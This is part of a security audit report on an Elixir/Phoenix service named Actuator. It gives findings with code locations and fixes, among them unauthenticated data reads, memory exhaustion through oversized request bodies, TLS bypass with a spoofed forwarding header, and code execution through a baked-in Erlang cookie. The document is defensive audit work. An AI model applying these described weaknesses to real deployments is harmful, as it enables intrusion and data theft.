## 9. Third-party Integrations

- Enforcement points: credentials resolved per call from `Actuator.Secrets` and sent as a raw `authorization` header (`action.ex:362-370`). Not bound to origin (C-3); leaks via Mint errors (H-1); plaintext HTTP allowed (H-3); responses stored and served unauthenticated (H-2). Outbound TLS verification is Req/Mint default (on); there is no per-spec override, which satisfies half of NFR-05.
- Channel client (authoring side): refuses `http://` unless `insecure: true` (`lib/actuator/channel/client.ex:54-58`); dev config sets `insecure: true` (`config/dev.exs:79`). It trusts the remote's `x-actuator-cursor` header with `String.to_integer/1` (L-11) and renders remote journal content through HEEx (escaped).
- Webhooks: callers are the inbound webhook. Authentication is a static bearer per caller. No HMAC over the body, no timestamp, no replay window beyond detection-id dedupe (`lib/actuator/jobs/dedupe.ex:173-193`), which only applies when the version names a detection-id field.
- Busybody directory (dev): registers the OS-assigned port with a service directory (`lib/actuator/application.ex:42-46`), advertising the unauthenticated dev server.
- Swoosh mailer: configured, unused; `/dev/mailbox` in dev.

## 10. Database Security

- Query construction: every query is Ecto with pinned parameters. No `fragment/1` with interpolation, no `Repo.query` with built strings in `lib/`. Raw SQL appears only in migrations with constant strings (`priv/repo/migrations/20261203024110_create_principals.exs:14-17`, `20261203055926_system_capabilities.exs:6`, `20261203053049_jobs_prd_statuses.exs:11-15`, `20261203023503_create_transducer_versions.exs:43-66`). No injection surface found.
- Access control: SQLite file, no DB users. Whoever can read the file reads tokens, results, journals and encrypted secrets; whoever can write it can rewrite the journal undetectably (M-2). `foreign_keys` is on (ecto_sqlite3 default).
- `binary_to_term` on stored blobs uses `[:safe]` (`lib/actuator/secrets.ex:82`).
- `ON DELETE` choices that destroy evidence and undo (H-8): `jobs.transducer_id` CASCADE (`20261124200000_create_jobs.exs:6`), `snapshots.job_id` CASCADE and `snapshots.api_spec_id` NULLIFY (`20261203011752_create_snapshots.exs:6-8`), `bindings.api_spec_id` CASCADE (`20261112204518_create_bindings.exs:8`), `transducer_versions.transducer_id` CASCADE (`20261203023503_create_transducer_versions.exs:6`), `callers.transducer_id` CASCADE, `corroborations.job_id` CASCADE, `journal.job_id` NULLIFY (`20261203014950_create_journal.exs:6`).
- Journal append-only is enforced only in application code. No trigger blocks `UPDATE`/`DELETE` on `journal`.
- Migration `20261203011548_api_specs_secret_name.exs:5-6` drops `auth_header` without migrating values; SQLite leaves the old plaintext in free pages and WAL until `VACUUM` (L-7).

### H-8 Unauthenticated deletes destroy before-states and run records (HIGH)

Deleting a transducer (`lib/actuator_web/live/transducer_live/index.ex:96` → `lib/actuator/transducers.ex:119`) cascades to its jobs, their snapshots (the before-states reversal and restoration write back), versions, bindings and callers; journal rows survive with `job_id` nulled. Deleting an API spec (`api_spec_live/index.ex:95` → `api_specs.ex:99`) cascades its bindings and nulls `snapshots.api_spec_id`, after which every contained change made through it can no longer be reversed or restored (`lib/actuator/jobs/reversal.ex:66-67`: "the API spec no longer exists"). With C-1, anyone can make a containment permanent and erase the run record. `ISSUES.md` lists the binding cascade as known; the snapshot and job cascades are not.

Recommendation: `ON DELETE RESTRICT` on everything referenced by a run, soft-delete for transducers and specs, and a DB trigger that refuses `UPDATE`/`DELETE` on `journal`.

### M-2 Journal tamper-evidence is an unkeyed hash chain; lineage is unsigned (MEDIUM)

Each address is `SHA-256(Merkel(prev, event))` (`lib/actuator/journal.ex:259-262`). Anyone with write access to the SQLite file can rewrite any entry and recompute every following address; `verify_all/0` will report intact. Exports take the first `prev` on trust (`lib/actuator/journal/export.ex:76-80`, `lib/mix/tasks/actuator.verify.ex`). Lineage carried over the channel is checked only for self-consistency (`channel_controller.ex:148-158`), so the authoring side can fabricate an approval history. PR-09 says "immutable"; the implementation is tamper-evident only against an editor who does not bother to recompute.

Recommendation: sign chain heads with a key not stored in the DB (or anchor them externally on a schedule), sign lineage on the authoring side and verify the signature on import.

## 11. Additional Findings

### H-2 Unauthenticated read of runs, detection bodies, target responses, journals (HIGH)

`GET /t/:name/jobs/:id`, `/t/:name/jobs/:id/journal`, `/t/:name/detections/:id/journal` and `/t/:name/mttc` are in a scope with no credential (`lib/actuator_web/router.ex:88-96`). `Job.view/1` returns the caller name, detection id, the full token (the detection body), and `result`, which holds the final marking including every target response, or the error and `left_in_effect` before-states (`lib/actuator/jobs/job.ex:41-61`). The journal export adds snapshots, every request path/query/body and every response (`lib/actuator_web/controllers/transducer_controller.ex:185-215`). Job ids are SQLite autoincrement integers; transducer names are listed at `/t/openapi.json`. Enumeration is a loop.

Recommendation: require a caller credential for the transducer, and return only that caller's runs.

### H-9 Unauthenticated resource exhaustion (HIGH)

- `Plug.Parsers` runs in the endpoint, before any route or credential, with `length: 128_000_000` and `:multipart` enabled for every path except `/t/*` (`lib/actuator_web/endpoint.ex:72-77, 93`). An anonymous `POST /` or `POST /channel/deploy` with 128 MB of JSON is read and decoded into BEAM terms (several times its wire size) before the 404 or 401. A handful in parallel exhausts memory. Multipart bodies spill to temp files.
- LiveView uploads accept 64 MB of any type, auto-upload, on three unauthenticated forms, then parse as YAML/OpenAPI or YANG (`config/config.exs:20`, `api_spec_live/form.ex:101-107, 136-151`).
- WebSocket frames are unbounded (section 5).
- `/t/*` is capped at 1 MB (`config/config.exs:23`, `endpoint.ex:79-91`), and `BodyLimit` rejects oversized `content-length` before reading (`lib/actuator_web/plugs/body_limit.ex:20-36`). That part is correct.

Recommendation: parse bodies after authentication or route-specific limits (channel deploy only behind `ChannelAuth`), a small global default, `max_frame_size` on the socket, and upload size proportional to need.

### H-10 Dev mode exposes LiveDashboard, debug errors and a live server-log stream on all interfaces (HIGH)

`mix phx.server` in dev binds `0.0.0.0` (`config/runtime.exs:45-47`) with `check_origin: false`, `debug_errors: true`, code reloading (`config/dev.exs:18-26`), `dev_routes: true` mounting LiveDashboard and the Swoosh mailbox with no auth (`config/dev.exs:52`, `lib/actuator_web/router.ex:143-157`), and the live-reload web console logger (`config/runtime.exs:51-53`, `assets/js/app.js:58-61`) that streams server logs to every browser that opens a page. Combined with M-1, anyone on the LAN who opens the dev server receives typed secret values in their browser console. LiveDashboard exposes process state (including LiveView assigns holding form params), ETS, and process kill. Busybody advertises the port. The dev `secret_key_base` and secrets seed are committed (`config/dev.exs:22, 76`), so any secret stored in a dev database is decryptable by anyone with the repo.

Recommendation: bind `127.0.0.1` in dev; keep `check_origin` on; never stream logs to the browser outside localhost.

### M-4 Worker and queue starvation by any single caller (MEDIUM)

There are four workers (`config/config.exs:14`). A `relax` action holds its worker inside `Gate.await/3` until approval or the time budget, polling the DB every second (`lib/actuator/jobs/gate.ex:106-131`). One caller posting detections that reach a relax occupies every worker for `time_budget_ms` (default 60 s). The queue bound is global across transducers (`lib/actuator/jobs.ex:358-361`, capacity 1000), so one caller can make every other transducer answer 503. No per-caller rate limit exists anywhere.

Recommendation: release the worker while waiting (persist the paused marking and resume on signal), per-caller and per-transducer quotas.

### M-5 Erlang distribution cookie baked into the container image (MEDIUM)

`mix release` generates `releases/COOKIE` at build time and the default `env.sh` starts the node with `RELEASE_DISTRIBUTION=sname`, listening on EPMD (4369) and a dynamic distribution port on all interfaces. `rel/Containerfile:253-269` ships that cookie inside the image and overrides neither. Anyone who can pull the image and reach those ports on the pod network has remote code execution. `DNSCluster` (`lib/actuator/application.ex:17`) will join any node that resolves under `DNS_CLUSTER_QUERY`.

Recommendation: `RELEASE_DISTRIBUTION=none` unless clustering is required; otherwise inject `RELEASE_COOKIE` at runtime and bind distribution to a private interface with TLS distribution.

### M-6 TLS entirely delegated to a proxy the app does not enforce (MEDIUM)

There is no `https:` endpoint; the Containerfile comment says Caddy terminates TLS (`rel/Containerfile:232-233`), but the app listens on `0.0.0.0` in plain HTTP. `force_ssl` uses `rewrite_on: [:x_forwarded_proto]` (`config/prod.exs:13-20`), which trusts that header from any client, so a client reaching the port directly sends `X-Forwarded-Proto: https` and is served over HTTP. Requests with `Host: localhost` or `127.0.0.1` are exempt. Caller tokens and the channel credential then cross the network in clear. The session cookie has no `secure` flag. NFR-05 requires TLS on the listener and the channel.

Recommendation: bind to the proxy's interface only, or terminate TLS in Bandit; drop `rewrite_on` unless the socket peer is the proxy; mark the cookie `secure` in prod.

### L-1 Transducer name enumeration (LOW)

`CallerAuth` passes unknown transducers through to a 404 and rejects known ones with 401 (`lib/actuator_web/plugs/caller_auth.ex:19-31`); `/t/openapi.json` lists enabled transducers with their request schemas (`lib/actuator_web/controllers/listener_spec_controller.ex:9-14`). Unauthenticated.

### L-2 Any caller can confirm any job of the transducer (LOW)

`actuate/2` for `"type": "confirmation"` does not compare the confirming caller with the job's caller (`lib/actuator_web/controllers/transducer_controller.ex:20-25, 150-166`; `lib/actuator/jobs.ex:330-354`). Confirmation ends the MTTC clock (PR-10), so any one caller can falsify another's metrics.

### L-3 Restore lock keyed on job id as requester (LOW)

`:global.trans({{__MODULE__, :restore}, id}, ...)` (`lib/actuator/jobs.ex:262`) uses the job id as the `LockRequesterId`. `:global` grants the same resource to the same requester id concurrently, so two simultaneous restores of the same job both enter, both pass the `status == "contained"` check and both set back; while restores of different jobs serialize. The intent ("one restoration of a run at a time") is inverted. Use `{{__MODULE__, :restore, id}, self()}`.

### L-4 Internal error detail returned to callers and pages (LOW)

`inspect(reason)` reaches the channel caller (`channel_controller.ex:137-138`), job results (`jobs.ex:612-616`, internal hostnames and IPs from transport errors, served unauthenticated), flashes (`api_spec_live/form.ex:192-197`, `transducer_live/show.ex:249, 277`). `config/dev.exs:9` sets `show_sensitive_data_on_connection_error: true` (dev only).

### L-5 Channel credential lifecycle (LOW)

- No rotation path. The credential is created once (`lib/actuator/channel.ex:25-35`) and replaced only by deleting the DB row.
- `credential/0` matches `{:ok, _}` and `{:error, :not_found}` only. After a seed change `Secrets.fetch/1` returns `{:error, :cannot_unlock}`, which raises `CaseClauseError` in every `ChannelAuth` call and in `Announce.init/1`, crashing the runtime at boot.
- `Announce.init/1` does `mkdir_p`, `touch`, `chmod`, `write` on a configured path (`lib/actuator/channel/announce.ex:26-30`), all following symlinks. An actor who can write the parent directory can redirect the plaintext credential. `terminate/2` deletes the file, so an unclean stop leaves it.

### L-6 Secret-at-rest construction (LOW)

`Comn.Secrets.Local` uses `SHA-256(ed25519 private key)` (which equals `SHA-256(seed)`) as the ChaCha20-Poly1305 key, with its own comment "In production, you'd use proper key derivation (HKDF)" (`deps/comn/lib/comn/secrets/local.ex:30-33`). The AAD is only `{created_at, algorithm}` (`local.ex:39-45`), not the secret name, so a DB writer can swap blobs between names and make spec A send secret B. There is no key id/version on the row; changing the seed bricks every secret and the channel (L-5). Bind the name into the AAD, derive per-purpose keys with HKDF, and support a key list for rotation.

### L-7 SQLite files world-readable; dropped plaintext may persist (LOW)

Dev and demo databases are created `0644` (`tmp/runtime.db`, `tmp/authoring.db`; `demo/two-nodes.sh:13-16` with the default umask). They hold detection bodies, target responses and caller hashes. The `auth_header` column held plaintext credentials before `20261203011548_api_specs_secret_name.exs`; dropping a column in SQLite does not scrub the pages. Run `VACUUM` (or `PRAGMA secure_delete=ON`) after that migration on any database that ever held real credentials, and create DB files `0600`.

### L-8 Telemetry: unbounded tag cardinality and full payloads (LOW)

`Telemetry.listener(:rejected, %{transducer: name, ...})` fires with the attacker-chosen path segment for non-existent transducers (`lib/actuator_web/controllers/transducer_controller.ex:100`), and the metrics tag by `:transducer` (`lib/actuator_web/telemetry.ex:57-61`). Any exporter attached later inherits unbounded series. `[:actuator, :journal, :recorded]` carries the entire event, including detection bodies and target responses (`lib/actuator/journal.ex:105-108`); by NFR-06 that is intended, which means every OTEL sink receives the same data as the journal and must be protected as such.

### L-9 Rejected-body field names are journaled (LOW)

A 422 journals up to 50 field names from the rejected body (`lib/actuator_web/controllers/transducer_controller.ex:61-64`). Names are caller-controlled strings of any length; values are not journaled, so the stated invariant holds, but an authenticated caller can still write arbitrary text into the immutable journal.

### L-11 Channel client crashes on a malformed cursor header (LOW)

`String.to_integer/1` on the remote's `x-actuator-cursor` (`lib/actuator/channel/client.ex:94-98`) raises on non-numeric input, crashing the deployments LiveView on every refresh against a misbehaving or hostile instance.

### I-1 Documentation contradicts code and PRD (INFORMATIONAL)

`ISSUES.md:48-52` records authentication as removed on instruction; `docs/prd.md` §7 says its absence ends with Release 1; the router moduledoc (`lib/actuator_web/router.ex:16-17`) codifies the absence. `ISSUES.md:55-60` (body not validated) and `ISSUES.md:69-74` (plaintext `auth_header`) describe code that no longer exists. An inheriting team will read these as the current threat model.

### I-2 Demo lamp server (INFORMATIONAL)

`demo/lamp.tcl:118` listens on all interfaces; `demo/lamp.tcl:75-81` reads whatever `Content-Length` says; JSON is built with `format` from the path id (`demo/lamp.tcl:32-34`). Demo only; do not run it on a shared network.

### I-3 CSP keeps `style-src 'unsafe-inline'` (INFORMATIONAL)

`lib/actuator_web/router.ex:27-32`, documented in `ISSUES.md:91-97`. `script-src 'self'` holds the line that matters. The one `Phoenix.HTML.raw/1` (`lib/actuator_web/live/authoring_live.ex:317`) renders the context map, whose labels are escaped (`lib/actuator/drawings.ex:420-421`) and whose symbols are re-serialised from an element allow-list (`lib/actuator/authoring/catalog.ex:128-209`), modulo M-8.

### I-4 Controls that are done right (INFORMATIONAL)

- Caller tokens: 256-bit, shown once, hashed, bound to one transducer, revocable (`lib/actuator/callers.ex`).
- Channel: bearer compared with `secure_compare`; client refuses plain HTTP outside dev (`channel_auth.ex:14`, `client.ex:54-58`).
- Listener body bounded before read; rejection journaling throttled per transducer and reason, so anonymous floods do not grow the chain (`body_limit.ex`, `lib/actuator/journal/rejections.ex:517-547`).
- Ecto everywhere, no string-built SQL.
- Secret values never become a column; `redact: true` on `secret_value`, `locked`, `token_hash`.
- Slot-bound templates percent-encode path segments; snapshot operations must be `GET` (`template.ex:136-150`, `binding.ex:113-116`).
- The CPN expression language is interpreted, not evaluated as code.
- `binary_to_term(..., [:safe])` on stored blobs.
- Journal writes fail closed: no run starts unrecorded (`transducer_controller.ex:104-107`).

## Prioritized recommendations

1. Put authentication in front of the admin plane and both releases' LiveViews, and bind to `127.0.0.1` by default (C-1, H-10, M-7). Until then, firewall the port to a single management host.
2. Derive the acting principal from the authenticated session; delete "Acting as", the free `author` field, and every path by which `system` can approve (C-2, H-5).
3. Bind each secret to allowed origins; make `base_url`/`secret_name` immutable once bound; forbid referencing `channel` from a spec; stop bundles from choosing secret bindings (C-3, H-5).
4. Replace `inspect(reason)` in journal, job result, snapshot and telemetry with a fixed error vocabulary; validate secrets as header-safe on entry; add `filter_parameters` for `secret`, `token`, `credential` (H-1, M-1).
5. Require a caller credential on every `/t/:name/*` GET and scope results to that caller (H-2).
6. Validate `base_url` (https only, deny loopback/link-local/private by default), set `redirect: false`, cap stored response size (H-3).
7. Remove the slot-less request shape; require a data model; fail closed on unknown types and bad patterns (H-4, M-9).
8. Make approved versions and their specs immutable; remove the legacy create/bind paths from runtime builds; re-run approval checks on channel import (H-5, H-6).
9. Make the artifacts directory server configuration constrained to a root (H-7).
10. `ON DELETE RESTRICT` on anything a run references; soft-delete; DB trigger blocking journal `UPDATE`/`DELETE` (H-8, M-2).
11. Move body parsing behind authentication with per-route limits; set `max_frame_size`; shrink uploads (H-9).
12. Derive effect from HTTP method and require snapshot + scope for every change (M-3).
13. Release paused relax runs from their worker; per-caller quotas (M-4).
14. `RELEASE_DISTRIBUTION=none` in the image, runtime cookie if clustering (M-5).
15. Terminate TLS in-app or bind only to the proxy; stop trusting `X-Forwarded-Proto` from arbitrary peers; `secure` cookie (M-6).
16. Harden xmerl (`allow_entities: false`, no atom creation) and bound YAML input (M-8).
17. Sign journal heads and lineage with keys outside the DB (M-2).
18. Fix the restore lock, channel credential case clause and symlink handling; bind secret name into AAD with HKDF and key versioning (L-3, L-5, L-6).
19. Update `ISSUES.md` and the router moduledoc to the real threat model (I-1).
